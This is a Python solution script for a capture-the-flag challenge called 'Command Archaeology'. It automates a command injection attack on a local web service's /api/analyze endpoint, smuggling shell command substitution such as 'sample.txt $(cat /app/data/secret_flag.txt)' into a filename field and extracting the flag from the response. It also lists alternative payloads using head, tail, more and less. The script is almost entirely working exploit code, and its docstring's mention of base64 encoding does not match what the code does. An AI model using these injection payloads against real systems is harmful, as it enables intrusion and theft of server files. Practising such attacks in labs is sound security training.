#!/usr/bin/env python3
"""
Solution script for Command Archaeology CTF Challenge
This script demonstrates the exploit programmatically
"""

import requests
import base64
import sys
import json

def exploit_command_archaeology(base_url="http://localhost:8087"):
    """
    Exploit the command injection vulnerability using base64 encoding
    """
    
    print("=" * 60)
    print("Command Archaeology - Automated Exploit")
    print("=" * 60)
    print()
    
    # Step 1: Verify the service is accessible
    print("[1] Checking if service is accessible...")
    try:
        response = requests.get(base_url, timeout=5)
        print(f"    ✓ Service is running (Status: {response.status_code})")
    except requests.exceptions.RequestException as e:
        print(f"    ✗ Service is not accessible: {e}")
        print(f"    Please ensure the service is running at {base_url}")
        return False
    print()
    
    # Step 2: Craft the payload
    print("[2] Crafting exploit payload...")
    
    # The command we want to execute (simple cat command)
    command = "cat /app/data/secret_flag.txt"
    print(f"    Command to execute: {command}")
    
    # Build the injection payload using command substitution
    payload = f"sample.txt $({command})"
    print(f"    Final payload: {payload}")
    print()
    
    # Step 3: Send the exploit
    print("[3] Sending exploit to server...")
    api_url = f"{base_url}/api/analyze"
    
    try:
        response = requests.post(
            api_url,
            json={"filename": payload},
            timeout=5
        )
        
        print(f"    Response status: {response.status_code}")
        
        if response.status_code == 200:
            data = response.json()
            output = data.get("output", "")
            
            # Step 4: Extract the flag
            print()
            print("[4] Checking for flag in output...")
            
            if "42BCN{" in output:
                # Extract just the flag
                import re
                flag_match = re.search(r'42BCN\{[^}]+\}', output)
                if flag_match:
                    flag = flag_match.group(0)
                    print()
                    print("=" * 60)
                    print("🎉 SUCCESS! Flag captured:")
                    print(f"    {flag}")
                    print("=" * 60)
                    return True
                else:
                    print("    ✓ Flag keyword found but couldn't extract it")
                    print(f"    Raw output:\n{output}")
                    return True
            else:
                print("    ✗ Flag not found in output")
                print(f"    Output: {output}")
                return False
        else:
            print(f"    ✗ Request failed")
            print(f"    Response: {response.text}")
            return False
            
    except requests.exceptions.RequestException as e:
        print(f"    ✗ Request failed: {e}")
        return False

def demonstrate_alternatives():
    """
    Show alternative exploitation methods
    """
    print()
    print("=" * 60)
    print("Alternative Exploitation Methods")
    print("=" * 60)
    print()
    
    alternatives = [
        ("cat", "cat /app/data/secret_flag.txt"),
        ("head", "head /app/data/secret_flag.txt"),
        ("tail", "tail /app/data/secret_flag.txt"),
        ("more", "more /app/data/secret_flag.txt"),
        ("less", "less /app/data/secret_flag.txt"),
    ]
    
    for name, command in alternatives:
        payload = f"sample.txt $({command})"
        print(f"{name.upper():10} | Payload: {payload}")
    
    print()

if __name__ == "__main__":
    # Parse command line arguments
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8087"
    
    # Run the exploit
    success = exploit_command_archaeology(base_url)
    
    # Show alternatives
    if success:
        demonstrate_alternatives()
    
    # Exit with appropriate code
    sys.exit(0 if success else 1)
